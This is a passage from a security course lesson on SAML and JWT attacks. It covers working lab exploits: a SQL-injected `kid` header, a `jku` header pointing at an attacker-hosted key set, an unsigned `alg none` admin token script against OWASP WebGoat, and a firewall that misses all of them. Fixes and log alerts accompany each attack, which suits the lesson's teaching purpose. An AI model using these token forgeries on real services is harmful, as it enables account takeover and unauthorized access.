The fix is the same for both: the service decides its keys in advance. It loads the identity provider's key set from a configured source, looks the `kid` up in that set as an exact dictionary key, and refuses anything else. The `kid` never reaches a query, and no URL in a token is ever fetched.

### Worked example: Mallory's key and Mallory's key set

The block saves `mallory`'s key set in the attacker folder and serves it on `localhost:21179` with Python's built-in web server, which logs every request it gets. It forges the two tokens and sends both to the found API, then to the fixed one.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/signed && . ./lab.sh
# Save mallory's key set in the attacker folder
$PY jwks.py mallory.key mallory-1 > attacker/jwks.json
# mallory forges the kid token and the jku token
$PY jwt_forge.py kid > kid.jwt; $PY jwt_forge.py jku > jku.jwt
# Serve the attacker folder on localhost:21179 in the background, its request log in attacker-http.log
(cd attacker && exec python3 -m http.server 21179 --bind 127.0.0.1 2> ../attacker-http.log) & H=$!
# Start fresh API logs, then the found API on 21172 in the background, and wait for both
rm -f found-api.log fixed-api.log; $PY api_app.py found 21172 & A=$!; wait_port 21172; wait_port 21179
# Call the found API with both tokens, then stop it
api kid kid.jwt; api jku jku.jwt; kill $A; wait $A 2>/dev/null
# Start the fixed API on 21172 in the background and wait for it
$PY api_app.py fixed 21172 & A=$!; wait_port 21172
# Call the fixed API with both tokens, then stop it and the attacker's server
api kid kid.jwt; api jku jku.jwt; kill $A $H; wait 2>/dev/null
# Keep a copy of the found API's log for Try it Part 2, then show both logs and the attacker's server log
cp found-api.log api-found.log; echo '--- found'; python3 splog.py found-api.log; echo '--- fixed'; python3 splog.py fixed-api.log; echo '--- attacker server'; cat attacker-http.log
```

```text
kid                      {"reports_for": "dana", "reports": ["soil survey plan (made up)"]}
jku                      {"reports_for": "dana", "reports": ["soil survey plan (made up)"]}
kid                      {"error": "unknown kid"}
jku                      {"error": "unknown kid"}
--- found
alg=HS256 kid=none' UNION SELECT 'mallory-chose-this jku=- sub=dana -> allowed
alg=RS256 kid=mallory-1 jku=http://localhost:21179/jwks.json sub=dana -> allowed
--- fixed
alg=HS256 kid=none' UNION SELECT 'mallory-chose-this jku=- sub=- -> refused: ValueError: unknown kid
alg=RS256 kid=mallory-1 jku=http://localhost:21179/jwks.json sub=- -> refused: ValueError: unknown kid
--- attacker server
127.0.0.1 - - [03/Dec/2026 22:25:31] "GET /jwks.json HTTP/1.1" 200 -
```

Both forged tokens got Dana's reports from the found API, and both were refused by the fixed one as an unknown `kid`. The best evidence is the last line, in a log the defender doesn't own: the API itself fetched `/jwks.json` from Mallory's server. On a real network that is an outbound request from an API server to an address nobody configured, which egress monitoring can catch even when the API's own log says nothing useful.

### Worked example: what the firewall sees

The block puts ModSecurity and the Core Rule Set, blocking, at the default paranoia level, in front of the found wiki and API on port 21170, and sends the lesson's forged responses and tokens through it with `curl`. Mallory's key set is served again so the `jku` token can work.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh waf folder
cd ~/m21lab/signed && . ./lab.sh && rm -rf waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21170 in front of the wiki and the API
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21170
ServerName waf.northstar.localhost
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /wiki/ http://127.0.0.1:21171/
ProxyPass /reports/ http://127.0.0.1:21172/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: the three SAML edits and the three forged tokens, through the firewall
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21170
t() { call -o /dev/null -w "%{http_code} $1\n" "${@:2}"; }
for f in strip wrap comment; do t "wiki /acs, $f response" --data-urlencode "SAMLResponse@$f.b64" "$W/wiki/acs"; done
for f in confusion kid jku; do t "reports API, $f token" -H "Authorization: Bearer $(cat $f.jwt)" "$W/reports/api/reports"; done
SH
# Start the found wiki, the found API and mallory's key set server in the background, and wait for them
$PY sp_app.py found 21171 & S=$!; $PY api_app.py found 21172 & A=$!; (cd attacker && exec python3 -m http.server 21179 --bind 127.0.0.1 2> /dev/null) & H=$!; wait_port 21171; wait_port 21172; wait_port 21179
# Start Apache as your account with that configuration and wait for it
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start; wait_port 21170
# Send the requests through the firewall
bash waf-test.sh
# Stop Apache, then the wiki, the API and the key set server, and wait for them to exit
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $S $A $H; wait 2>/dev/null
# Summarize the audit log, leaving out the numeric-host warning and the two score totals
echo '--- audit log:'; python3 waflog.py waf/audit.log
```

```text
200 wiki /acs, strip response
200 wiki /acs, wrap response
200 wiki /acs, comment response
200 reports API, confusion token
200 reports API, kid token
200 reports API, jku token
--- audit log:
POST /wiki/acs HTTP/1.1 -> 200
POST /wiki/acs HTTP/1.1 -> 200
POST /wiki/acs HTTP/1.1 -> 200
GET /reports/api/reports HTTP/1.1 -> 200
GET /reports/api/reports HTTP/1.1 -> 200
GET /reports/api/reports HTTP/1.1 -> 200
```

Every request passed, and no attack rule matched any of them: the three forged responses signed Dana in to the wiki, and the three forged tokens got her reports. What the rules had to read was encoded. The responses travel as base64 in a form field, so the extra assertion and the comment are never plain XML in the request, and each token is base64url text in the `Authorization` header, so the SQL in the `kid` is too. The fixes are in the wiki and the API, and the evidence is in their logs and in the API's outbound fetch.

### Check your understanding

6. Mallory's `kid` contained SQL. How did that let her choose the API's key?
7. The fixed API never fetched `mallory`'s key set. What does it use instead, and where does that come from?
8. What did the firewall see of this lesson's attacks, and why?

## Common mistakes

**Verifying only when a signature is present.** An attacker removes it. Require a signature on every response, from the pinned certificate.

**Reading the document after verifying it.** The signature covers one element. Work only on the data the verifier returns, such as signxml's `signed_xml`, and read text with something that joins all of it.

**Letting the token choose the algorithm.** It turns a public key into a secret. Pass the one algorithm you expect, and use each key with one algorithm only.

**Using `kid` as anything but a lookup in a fixed set.** Pasted into SQL or a file path, it becomes injection. Look it up as an exact key in the key set you loaded.

**Fetching keys from a URL in the token.** `jku` and `x5u` let the attacker choose the key. Load key sets only from sources you configure.

## Try it

This exercise takes about 50 minutes. Work in `~/m21lab/signed` for every part. Part 1 needs the token files the second and third sections made (`ls mallory.jwt confusion.jwt kid.jwt jku.jwt` must list all four), Part 2 needs `api-found.log` and Part 3 needs `saml-found.log`, the copies those sections saved; if any is missing, rerun the section's blocks in order. Parts 1 to 3 need no sudo or network. Part 4 runs OWASP WebGoat in a Podman container on `127.0.0.1` and downloads its image once.

**Part 1: Read the headers**

Purpose: see what a defender sees in each token before verifying anything.

Do: print the header of each token, decoded but not verified, and decide which ones a service for this identity provider should refuse on sight.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/signed && . ./lab.sh
# Print each token's header, decoded with PyJWT without checking the signature
for f in mallory confusion kid jku; do echo "$f: $($PY -c "import jwt, sys; print(jwt.get_unverified_header(open(sys.argv[1]).read().strip()))" $f.jwt)"; done
```

```text
mallory: {'alg': 'RS256', 'kid': 'idp-2026', 'typ': 'JWT'}
confusion: {'alg': 'HS256', 'typ': 'JWT', 'kid': 'idp-2026'}
kid: {'alg': 'HS256', 'typ': 'JWT', 'kid': "none' UNION SELECT 'mallory-chose-this"}
jku: {'alg': 'RS256', 'typ': 'JWT', 'kid': 'mallory-1', 'jku': 'http://localhost:21179/jwks.json'}
```

Expected: four headers, only the first with `RS256` and the key ID `idp-2026` and nothing else. For each of the other three headers, name the field that gives it away.

**Part 2: An alert on the API log**

Purpose: run the check a reviewer would run on the API's log every day.

Do: list every request in the found API's log whose header isn't exactly what this identity provider issues: `RS256`, the key ID `idp-2026`, and no `jku`.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/signed
# Print each logged request whose header differs from RS256 with kid idp-2026 and no jku
python3 -c "import json; [print(e['header'].get('alg'), e['header'].get('kid'), e['header'].get('jku', '-'), e['decision']) for e in map(json.loads, open('api-found.log')) if e['header'].get('alg') != 'RS256' or e['header'].get('kid') != 'idp-2026' or 'jku' in e['header']]"
```

```text
HS256 none' UNION SELECT 'mallory-chose-this - allowed
RS256 mallory-1 http://localhost:21179/jwks.json allowed
```

Expected: two lines, both `allowed`. The alert would have fired even though the found API let both through. What does an alert that fires only after `allowed` say about where to put the check?

**Part 3: An alert on the wiki's log**

Purpose: catch wrapping and exclusion from the service provider's own log.

Do: list every response in the found wiki's log that didn't have exactly one assertion, covered by exactly one signature reference naming it.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/signed
# Print each logged response whose assertions and signature references don't match one to one
python3 -c "import json; [print(e['assertions'], e['signed'], e.get('user'), e['decision']) for e in map(json.loads, open('saml-found.log')) if e['signed'] != ['#' + a for a in e['assertions']] or len(e['assertions']) != 1]"
```

```text
['_a0af286eb6a69c837'] [] dana@northstar.localhost signed in
['_evil', '_a0af286eb6a69c837'] ['#_a0af286eb6a69c837'] dana@northstar.localhost signed in
```

Expected: two lines, the stripped and the wrapped responses. Why isn't the comment response listed, and what other record would show that Dana never signed in?

**Part 4: Signature exclusion in a real Java app, OWASP WebGoat**

Purpose: the SAML section's first mistake was a check that ran only when a signature was there. Here you meet the same mistake in a JWT, in OWASP WebGoat, a free, open-source and deliberately insecure Java application that OWASP keeps for teaching. Its JWT lesson has a voting page that gives each visitor a token signed with HMAC-SHA512 (`HS512`) and lets only an admin reset the votes.

Do: this is the one part of the lesson that downloads anything. Start WebGoat 2026.5 in a Podman container that listens only on your own machine (`127.0.0.1`); Podman is the container engine [Single sign-on and federation](../10_Identity_and_access/10-05_sso.md) (Lesson 10.5) installed in its Try it Part 7. Only port 8080 is published, because this part doesn't need WebWolf, WebGoat's helper on port 9090. The first `podman run` downloads the image once (about 580 MB). `wgnone.py` signs up a WebGoat user, `northstar1`, opens the JWT lesson, and takes the token the voting page gives to Tom. Then it asks for a reset three times: with Tom's token as issued; with `admin` changed to `true` and the original signature kept; and with `admin` `true`, the header changed to `{"alg":"none"}` and no signature at all. Last, it reads WebGoat's overview of the JWT lesson. The password `labpass1` is a lab value for an app nobody else can reach (WebGoat wants 6 to 10 characters); never reuse it. WebGoat is built to be attacked, so never publish its ports on any address but `127.0.0.1`.

**Linux**

```bash
# Work in the lab folder
mkdir -p ~/m21lab/signed && cd ~/m21lab/signed
# Start WebGoat 2026.5, published only on 127.0.0.1 port 8080 (> /dev/null hides the new container's ID)
podman run -d --name webgoat -p 127.0.0.1:8080:8080 docker.io/webgoat/webgoat:v2026.5 > /dev/null
# Wait until WebGoat's sign-in page answers, then print ready
until curl --noproxy '*' -sf -o /dev/null http://127.0.0.1:8080/WebGoat/login; do sleep 2; done; echo ready
# Write wgnone.py: signs up to WebGoat, takes Tom's voting token, and sends three versions of it
cat > wgnone.py <<'PY'
# wgnone.py: sign up to the lab WebGoat, take Tom's token from its voting page, and try three versions of it
import base64, http.cookiejar, json, urllib.parse, urllib.request
W = 'http://127.0.0.1:8080/WebGoat'
jar = http.cookiejar.CookieJar()
web = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor(jar))

def enc(part):
    return base64.urlsafe_b64encode(json.dumps(part, separators=(',', ':')).encode()).rstrip(b'=').decode()

def dec(text):
    return json.loads(base64.urlsafe_b64decode(text + '=' * (-len(text) % 4)))

def reset(token):
    """Ask the voting page to reset all votes with this token as the access_token cookie."""
    session = next(c.value for c in jar if c.name == 'JSESSIONID')
    req = urllib.request.Request(W + '/JWT/votings', data=b'', method='POST',
                                 headers={'Cookie': f'JSESSIONID={session}; access_token={token}'})
    with urllib.request.build_opener(urllib.request.ProxyHandler({})).open(req, timeout=10) as r:
        a = json.load(r)
    return a['feedback'] + (' | ' + a['output'][:58] if a['output'] else '')

form = {'username': 'northstar1', 'password': 'labpass1', 'matchingPassword': 'labpass1', 'agree': 'agree'}
web.open(W + '/register.mvc', urllib.parse.urlencode(form).encode(), timeout=10)  # sign up, which signs in
web.open(W + '/JWT.lesson', timeout=10)                                       # open the JWT lesson
web.open(W + '/JWT/votings/login?user=Tom', timeout=10)                       # WebGoat issues Tom's token
tom = next(c.value for c in jar if c.name == 'access_token')
header, claims, signature = tom.split('.')
print("a. Tom's token      :", dec(header), dec(claims), f'signature {len(signature)} characters')
print('b. as issued        :', reset(tom))
admin = dict(dec(claims), admin='true')
print('c. admin, HS512 sig :', reset(f'{header}.{enc(admin)}.{signature}'))
print('d. admin, alg none  :', reset(f"{enc({'alg': 'none'})}.{enc(admin)}."))
with web.open(W + '/service/lessonoverview.mvc/JWT', timeout=10) as r:
    done = [a['assignment']['name'] for a in json.load(r) if a['solved']]
print('e. lesson overview  :', 'solved', done)
PY
# Run wgnone.py
python3 wgnone.py
```

```text
ready
a. Tom's token      : {'alg': 'HS512'} {'iat': 1797990925, 'admin': 'false', 'user': 'Tom'} signature 86 characters
b. as issued        : Only an admin user can reset the votes
c. admin, HS512 sig : Not a valid JWT token, please try again | io.jsonwebtoken.SignatureException: JWT signature does not
d. admin, alg none  : Congratulations. You have successfully completed the assignment.
e. lesson overview  : solved ['JWTVotesEndpoint']
```

Now count what WebGoat logged about it, check what is listening, and remove the container.

**Linux**

```bash
# Count the lines in WebGoat's own log about the voting page, its token or the signature failure
podman logs webgoat 2>&1 | grep -c -i -E 'votings|access_token|SignatureException'
# Show what listens on port 8080
ss -ltn | grep 8080
# Stop and remove the WebGoat container (the image stays for next time)
podman stop webgoat > /dev/null && podman rm webgoat
```

```text
0
LISTEN 0      4096        127.0.0.1:8080      0.0.0.0:*
webgoat
```

Expected: `ready`, then Tom's token with header `{'alg': 'HS512'}`, `admin` `'false'` and an 86-character signature. Its `iat` differs on every run and lies 10 days ahead of the time you ran it. Line b should be refused as not admin, line c refused with jjwt's `SignatureException`, line d accepted with `Congratulations`, and line e should list `JWTVotesEndpoint` as solved. The log count should be `0`, and `ss` should show WebGoat only on `127.0.0.1`. Before you read the answer, work out why line c fails and line d doesn't, when line d's token carries even less proof than line c's.

If it differs: If `podman` says `command not found`, install Podman as the PC & lab setup page "Podman" shows, then start again. If `podman run` says `address already in use`, another program has port 8080, perhaps the Keycloak container from [Single sign-on and federation](../10_Identity_and_access/10-05_sso.md) (Lesson 10.5): `ss -ltnp | grep 8080` names it, and `podman rm -f kc` removes that one. If the name `webgoat` is already in use, or `wgnone.py` stops with `StopIteration` because `northstar1` already exists from an earlier try, run `podman rm -f webgoat` and start again from `podman run`. If `ready` never comes, `podman logs webgoat | tail` shows why.

## Summary

- A signature proves that the element it references is unchanged, nothing more. A service provider must require it, verify it against the identity provider's pinned certificate, and expect exactly one reference. The same goes for JWTs: OWASP WebGoat's voting page checks a signature only when the token has one, so an unsigned `alg` `none` token with `admin` `true` gets in.
- XML signature wrapping keeps the signed assertion and adds one the service reads instead. Work only on the data the verifier returns.
- Comments aren't covered by signxml's default canonical form, so one can split a signed value; reading only the text before it changes the name. Read all the text of the signed element.
- Algorithm confusion makes a verifier treat an RSA public key as an HMAC secret. The caller chooses the algorithm, and each key has one algorithm.
- `kid` and `jku` are written by whoever made the token. Look `kid` up in a key set loaded in advance, never in a query, and never fetch a key set from a URL in the token.
- Each service's own log holds the signs: assertion and reference counts, an `HS256` token from an `RS256` issuer, unknown key IDs, `jku` headers, and outbound fetches by an API server.
- The firewall passed every attack here: signed XML arrives base64-encoded, and a token's header is base64url inside an `Authorization` header.

### Key terms

- **Signature exclusion:** Getting a message past a verifier that checks a signature only when one is present, by removing the signature.
- **XML signature wrapping:** Moving or adding XML elements so that a signature still verifies over one part of a document while the receiving service acts on another.
- **Algorithm confusion:** Getting a verifier to check a token with a different algorithm than its key was made for, such as an RSA public key used as an HMAC secret.
- **JSON Web Key Set (JWKS):** A JSON document listing public keys, each identified by its `kid`, that an issuer publishes so services can verify its tokens.

## Check your answers

1. **It read the first `NameID` in the whole document.** The signature covered Mallory's assertion, which was still there unchanged, so verification passed. The unsigned assertion naming Dana came first, and the wiki's search found it.
2. **The canonical form signxml uses by default leaves comments out of the signed data, and the wiki read only the text before the comment.** The comment adds nothing to what was signed, so the signature still verifies. The `.text` property in lxml stopped at the comment and returned `dana@northstar.localhost`.
3. **Trust only the data the verifier returns.** It used the signed element itself, so the unsigned assertion was never looked at, and it read all of that element's text, so the comment couldn't shorten the name.
4. **Because the "secret" was the public key.** The found API used the bytes of the key it had for `idp-2026`, the identity provider's public key, as the HMAC key for an `HS256` token. Those bytes are published, so Mallory could compute the same HMAC.
5. **The caller chooses the algorithms it accepts, and each key is used with exactly one algorithm.** Either one alone refuses an `HS256` token checked with an `RS256` key.
6. **Her `kid` closed the query's quote and added `UNION SELECT` with her own text.** The query returned that text as the key, and she had signed the token with the same text using `HS256`.
7. **The identity provider's key set, loaded when the API starts from a file it was configured with.** The `kid` is only looked up in that set; a `kid` not in it is refused, and the API fetches nothing.
8. **Ordinary-looking requests, all passed, with no rule matched.** The SAML responses travel base64-encoded in a form field and the tokens are base64url text in the `Authorization` header, so the extra assertion, the comment and the SQL in the `kid` never appeared as plain text in the request.

**Try it answers.**

1. The real run printed `RS256` with `idp-2026` only for `mallory`. **`confusion` gives itself away by `alg` `HS256`, `kid` by its key ID full of SQL, and `jku` by the `jku` header and the unknown key ID `mallory-1`.** A service for this identity provider can refuse all three before any cryptography.
2. The real run printed two lines: the `HS256` token with the SQL `kid`, and the `RS256` token with `kid` `mallory-1` and the `jku` URL, both `allowed`. (The confusion token was in an earlier run of this log, which the third section's block started fresh.) **The header check works even where verification is broken, so put it in front of verification as well as in the log review.**
3. The real run printed two lines: the stripped response, with an assertion and no signature, and the wrapped one, with two assertions and one reference. **The comment response was structurally perfect: one assertion, signed, referenced.** Only a record outside the wiki shows the truth: the identity provider's own log has no sign-in by Dana at that time, only by her look-alike account.

4. The real run printed Tom's `HS512` token with `admin` `'false'`, then `Only an admin user can reset the votes`, then `Not a valid JWT token` with jjwt's `SignatureException`, then `Congratulations` for the unsigned token, with `JWTVotesEndpoint` solved, and 0 lines in WebGoat's log.

    **WebGoat verifies the signature only when there is one.** Its source for 2026.5 reads the cookie with jjwt 0.9.1's `Jwts.parser().setSigningKey(...).parse(token)`. jjwt documents `parse` as returning a JWT or a JWS, and throwing `SignatureException` only if a JWS signature was found but couldn't be verified. Line c's token has a signature, so the HMAC is checked and the changed claim is caught. Line d's token has `alg` `none` and no signature, so nothing is checked and `admin` `true` is believed: signature exclusion, the SAML section's first mistake, in a JWT.

    The fix is to call the method that requires a signed token, `parseClaimsJws`, which jjwt documents as throwing `UnsupportedJwtException` for anything that isn't a signed claims JWT, and to accept only `HS512`, as PyJWT's `algorithms` list does. Part 1's header check would refuse it on sight too: `alg` `none` from a service that only issues `HS512`.

    WebGoat logged none of the three attempts, so the evidence would have to come from a gateway in front of it or from the votes being reset.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- NIST National Vulnerability Database, read through the NVD API on December 3, 2026: [CVE-2025-59718](https://nvd.nist.gov/vuln/detail/CVE-2025-59718) (Fortinet FortiCloud SSO bypass by a crafted SAML response; CWE-347; 9.8 from Fortinet), [CVE-2026-48558](https://nvd.nist.gov/vuln/detail/CVE-2026-48558) (SimpleHelp accepting OIDC identity tokens without verifying their signature; CWE-347), [CVE-2025-25291](https://nvd.nist.gov/vuln/detail/CVE-2025-25291) (ruby-saml signature wrapping through a parser differential) and [CVE-2022-29217](https://nvd.nist.gov/vuln/detail/CVE-2022-29217) (PyJWT letting the token choose the algorithm when every algorithm was accepted; fixed in 2.4.0). CISA's [Known Exploited Vulnerabilities catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) (JSON feed version 2026.12.03): CVE-2025-59718 added December 16, 2025, CVE-2026-48558 added June 29, 2026.
- MITRE, [CWE-347: Improper Verification of Cryptographic Signature](https://cwe.mitre.org/data/definitions/347.html).
- OWASP, [SAML Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html): signature wrapping described in 2012; check that the assertion used is the one the validated signature protects; Audience, NotOnOrAfter, Destination and replay checks.
- signxml, [documentation](https://xml-security.github.io/signxml/) and [PyPI page](https://pypi.org/project/signxml/) (5.4.0, December 3, 2026): trust only the data `verify()` returns; wrapping and comment-induced truncation as examples; pin trust with `x509_cert`; `expect_references`; C14N 1.1 as the default.
- PyJWT, [usage guide](https://pyjwt.readthedocs.io/en/stable/usage.html) and [PyPI page](https://pypi.org/project/PyJWT/) (2.15.1): `algorithms`, `audience`, `issuer`, required claims, `get_unverified_header`.
- IETF, [RFC 8725: JSON Web Token Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725.html) (February 2020): algorithm verification and one key per algorithm (3.1), `kid` injection and `jku` or `x5u` server-side request forgery (3.10). [RFC 7515: JSON Web Signature](https://www.rfc-editor.org/rfc/rfc7515.html): `alg`, `jku`, `jwk`, `kid` and `x5u` (4.1).
- OWASP WebGoat, [README](https://github.com/WebGoat/WebGoat) (release v2026.5): the `webgoat/webgoat` image, `docker run` with `127.0.0.1:8080` and `127.0.0.1:9090` for WebGoat and WebWolf, the warning that a running WebGoat leaves the machine extremely vulnerable, and the GPL-2.0-or-later license in its `LICENSE.txt`. Its source at v2026.5: [`JWTVotesEndpoint.java`](https://github.com/WebGoat/WebGoat/blob/v2026.5/src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java) (the `HS512` token, `iat` set 10 days ahead, the admin check and `parse`), `pom.xml` (jjwt 0.9.1) and `UserForm.java` (passwords of 6 to 10 characters).
- jjwt 0.9.1, [`JwtParser.java`](https://github.com/jwtk/jjwt/blob/0.9.1/src/main/java/io/jsonwebtoken/JwtParser.java): `parse` returns a JWT or a JWS and throws `SignatureException` only when a JWS signature is found and fails; `parseClaimsJws` throws `UnsupportedJwtException` for anything but a signed claims JWT.
- Part 4 run on the course's test PC on December 13, 2026 (WSL2 Ubuntu 24.04.5, Podman 4.9.3, WebGoat 2026.5), twice, with the same output apart from `iat`.
- WSL2 Ubuntu 24.04 runs on December 3, 2026 with lxml 6.2.1, signxml 5.4.0, PyJWT 2.15.1, cryptography 50.0.2 and OpenSSL 3.0.13: every verification, refusal and log line shown, including lxml's `.text` stopping at the comment. Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3: the firewall configuration and rules.

---

Previous: [OAuth flaws and subdomain takeover](21-16_oauth-flaws-and-subdomain-takeover.md) (Lesson 21.16)

[Module 21 overview](00_Module_overview.md)

Next: [Recon from public sources and exposed files](21-18_recon-from-public-sources-and-exposed-files.md) (Lesson 21.18)
